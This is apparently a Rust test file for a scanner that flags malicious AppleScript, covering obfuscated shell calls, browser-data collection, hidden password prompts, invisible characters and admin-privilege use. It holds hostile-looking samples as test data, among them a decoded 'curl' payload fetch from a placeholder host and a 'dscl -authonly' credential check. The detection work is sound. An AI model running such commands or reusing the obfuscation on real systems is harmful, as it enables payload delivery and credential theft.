use yopo_rs::check_applescript as scan;

#[test]
fn web_samples_are_analyzed_without_a_shell_wrapper() {
    let r = scan(include_str!(
        "../../../fixtures/obfuscated-shell.applescript"
    ));
    assert_eq!(
        r.local_view()["previews"][0],
        "curl https://example.invalid/payload"
    );
    assert!(r.target().is_none());
    assert!(
        r.findings
            .iter()
            .any(|f| f.id == "apple-shell" && f.line == 2)
    );
    for (source, id) in [
        (
            include_str!("../../../fixtures/browser-collection.applescript"),
            "browser-data",
        ),
        (
            include_str!("../../../fixtures/password-prompt.applescript"),
            "hidden-answer",
        ),
    ] {
        let r = scan(source);
        assert!(r.findings.iter().any(|f| f.id == id));
        assert!(r.code() >= 10);
    }
}

#[test]
fn resolved_text_stays_local() {
    let r = scan(
        r#"(* do shell script "ignored" (* nested *) *)
set x to ("e" & ASCII character 99) & string id {104,111}
set choices to {"other", X & " PRIVATE--VALUE"} -- comment
do shell script item -1 of choices"#,
    );
    let view = r.local_view();
    assert_eq!(view["previews"][0], "echo PRIVATE--VALUE");
    assert!(
        view["decoded"]
            .as_str()
            .unwrap()
            .contains("do shell script \"echo PRIVATE--VALUE\"")
    );
    for s in [
        r.render(),
        r.export().to_string(),
        r.markdown(),
        format!("{r:?}"),
    ] {
        assert!(!s.contains("PRIVATE"));
    }
}

#[test]
fn unresolved_values_never_become_shell_previews() {
    for expr in [
        "item 0 of {\"a\"}",
        "item 3 of {\"b\"}",
        "item 1 of {\"a\",unknown}",
        "string id {65,}",
        "character id 55296",
        "\"a\" & unknown",
    ] {
        let r = scan(&format!("do shell script {expr}"));
        assert_eq!(r.coverage(), "Partial");
        assert_eq!(r.local_view()["previews"], serde_json::json!([]));
    }
    let r =
        scan("set x to \"old\"\nset x to unknown\ndo shell script x\ndo shell script \"echo ok\"");
    assert_eq!(r.local_view()["previews"], serde_json::json!(["echo ok"]));
    assert!(
        r.local_view()["decoded"]
            .as_str()
            .unwrap()
            .contains("do shell script x")
    );
}

#[test]
fn bounded_input_and_expansion() {
    assert_eq!(scan("").code(), 2);
    assert_eq!(scan(&"x".repeat(262145)).code(), 2);
    assert_eq!(scan(&"(".repeat(50000)).coverage(), "Partial");
    let r = scan(&format!(
        "set x to \"a\"\n{}",
        "set x to x & x\n".repeat(80)
    ));
    assert_eq!(r.coverage(), "Partial");
}

#[test]
fn assignment_tracks_argument_but_never_assumes_stdout() {
    let r = scan(
        r#"set x to "old"
set x to do shell script (base64 "ZWNobw==") & "20" as hex & quoted form of "hello world" with administrator privileges
do shell script x"#,
    );
    assert_eq!(
        r.local_view()["previews"],
        serde_json::json!(["echo 'hello world'"])
    );
    assert!(r.findings.iter().any(|f| f.id == "sudo"));
    assert_eq!(r.coverage(), "Partial");
}

#[test]
fn control_characters_are_visible_in_unresolved_text() {
    // Line and paragraph separators and the Arabic letter mark hide text too.
    for mark in ['\u{202e}', '\u{2028}', '\u{2029}', '\u{61c}'] {
        let r = scan(&format!("unknown {mark} text"));
        assert!(r.findings.iter().any(|f| f.id == "invisible"), "{mark:?}");
        assert!(!r.local_view()["decoded"].as_str().unwrap().contains(mark));
        let shell = yopo_rs::check(&format!("echo a{mark}b"));
        assert!(
            shell.findings.iter().any(|f| f.id == "invisible"),
            "{mark:?}"
        );
    }
}

#[test]
fn a_literal_shell_argument_reaches_the_new_rules() {
    let report = scan("do shell script \"dscl . -authonly u p\"");
    assert_eq!(report.code(), 11);
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.id == "password-validation")
    );
}
